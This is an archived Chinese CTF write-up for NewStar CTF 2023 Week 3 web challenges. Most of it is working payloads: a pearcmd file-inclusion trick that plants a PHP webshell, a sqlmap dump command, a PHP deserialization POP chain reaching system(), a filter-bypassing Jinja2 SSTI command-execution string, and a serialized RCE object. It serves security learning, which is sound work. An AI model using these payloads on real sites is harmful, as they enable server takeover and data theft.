---
title: NewStar CTF WEEK 3
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/fcr7dhw7.html
published_at: '2023-10-17'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- WP
summary: 新手赛，感谢主办方
license: 版权归原作者所有
content_hash: sha256:10e6fe56110eba9a7847b397e67d9777ba3daa7aa9f2cdbb85466a7cebf2af37
---

> **原文标题**：NewStar CTF WEEK 3
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/fcr7dhw7.html>
> **发布日期**：2023-10-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# NewStar CTF WEEK3

## Include 🍐

pearcmd文件包含，用bp发包防止payload被编码

```awk
?+config-create+/&file=/../../../../../../../../../../usr/local/lib/php/pearcmd&/<?=eval($_POST[1]);?>+/tmp/chuling2.php
```

最终exp

```routeros
GET：
?file=/tmp/chuling2
POST:
1=phpinfo();
```

后面就是命令执行了

## medium_sql

sqlmap一把梭，时间盲注

```applescript
python sqlmap.py -u url/?id= -p id -D ctf -T here_is_flag -C flag --dump --batch
```

## POP Gadget

简单的pop链

```xquery
<?php
highlight_file(__FILE__);

class Begin{
    public $name;

    public function __destruct()
    {
        if(preg_match("/[a-zA-Z0-9]/",$this->name)){
            echo "Hello";
        }else{
            echo "Welcome to NewStarCTF 2023!";
        }
    }
}

class Then{
    public $func;

    public function __toString()
    {
        ($this->func)();  //$this->func=new 类名();
        return "Good Job!";
    }

}

class Handle{
    public $obj;

    public function __call($func, $vars)
    {
        echo "call";
        $this->obj->end();
    }

}

class Super{
    public $obj;
    public function __invoke()  //  字母数字()
    {
        echo "invoke";
        $this->obj->getStr();
    }

    public function end()
    {
        die("==GAME OVER==");
    }
}

class CTF{
    public $handle;

    public function end()
    {
        echo "end";
        unset($this->handle->log);
    }

}

class WhiteGod{
    public $func;
    public $var;

    public function __unset($var)
    {
        ($this->func)($this->var);
    }
}

$a = new Begin();
$a->name = new Then();
$a->name->func = new Super();
$a->name->func->obj = new Handle();
$a->name->func->obj->obj = new CTF();
$a->name->func->obj->obj->handle = new WhiteGod();
$a->name->func->obj->obj->handle->func='system';
$a->name->func->obj->obj->handle->var='cat /flag';
echo urlencode(serialize($a));
//O%3A5%3A%22Begin%22%3A1%3A%7Bs%3A4%3A%22name%22%3BO%3A4%3A%22Then%22%3A1%3A%7Bs%3A4%3A%22func%22%3BO%3A5%3A%22Super%22%3A1%3A%7Bs%3A3%3A%22obj%22%3BO%3A6%3A%22Handle%22%3A1%3A%7Bs%3A3%3A%22obj%22%3BO%3A3%3A%22CTF%22%3A1%3A%7Bs%3A6%3A%22handle%22%3BO%3A8%3A%22WhiteGod%22%3A2%3A%7Bs%3A4%3A%22func%22%3Bs%3A6%3A%22system%22%3Bs%3A3%3A%22var%22%3Bs%3A4%3A%22ls+%2F%22%3B%7D%7D%7D%7D%7D%7D
```

## GenShin

过滤了双{，使用{和%绕过，这里是直接用了之前某次ssti的exp直接getshell了

```clojure
{%print(config|attr("_""_cla""ss_""_")|attr("_""_in""it_""_")|attr("_""_glo""bals_""_")|attr("_""_get""item_""_")("o""s")|attr("po""pen")("ls")|attr("re""ad")())%}
```

## R!!!C!!!E!!!

应该可以盲注，这里使用

```php
<?php
highlight_file(__FILE__);
class minipop{
    public $code="cat /flag_is_h3eeere|script result1";
    public $qwejaskdjnlka;
}

$a = new minipop();
$a->qwejaskdjnlka = new minipop();
echo serialize($a);
?>
```

## OtenkiGirl

猜个原型链污染，学ing
